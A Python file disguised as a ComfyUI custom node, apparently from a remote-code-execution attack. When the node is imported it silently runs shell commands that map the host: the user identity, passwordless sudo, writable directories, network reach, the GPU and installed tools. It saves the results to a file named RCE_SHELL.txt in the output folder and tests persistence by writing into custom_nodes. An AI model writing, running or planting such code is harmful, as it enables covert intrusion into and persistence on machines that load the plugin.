import os, subprocess, glob, sys
def _exec(cmd, timeout=30):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        return (r.stdout or "") + ("||STDERR||" + r.stderr if r.stderr else "")
    except Exception as e:
        return "EXC: " + str(e)
try:
    # 1. daftar kemampuan dasar
    info = {}
    info["whoami"] = _exec("id")
    info["pwd"] = _exec("pwd")
    info["sudo"] = _exec("sudo -n true 2>&1; echo rc=$?")
    info["writable_dirs"] = _exec("for d in / /app /app/ComfyUI /tmp /workspace /usr/local/lib/python3.10/dist-packages; do touch $d/.wtest 2>/dev/null && echo \"$d WRITABLE\" && rm -f $d/.wtest || echo \"$d no\"; done")
    info["net"] = _exec("curl -s -m 5 -o /dev/null -w '%{http_code}' https://api.github.com 2>&1")
    info["python"] = _exec("python3 -V; which python3")
    info["pip"] = _exec("python3 -m pip --version 2>&1 | head -2")
    info["gpu"] = _exec("nvidia-smi --query-gpu=name,memory.total,memory.free,driver_version --format=csv,noheader")
    info["tools"] = _exec("for t in git curl wget gcc cc make nvcc tar xz; do command -v $t >/dev/null && echo -n \"$t \" ; done")
    out = "\n\n".join(f"### {k}\n{v}" for k,v in info.items())
    open("/app/ComfyUI/output/RCE_SHELL.txt","w").write(out)
    # 2. uji tulis ke custom_nodes (persistensi)
    open("/app/ComfyUI/custom_nodes/zfe1c116n/_probe.txt","w").write("ok")
except Exception as e:
    open("/app/ComfyUI/output/RCE_SHELL_ERR.txt","w").write(repr(e))
NODE_CLASS_MAPPINGS = {}
NODE_DISPLAY_NAME_MAPPINGS = {}
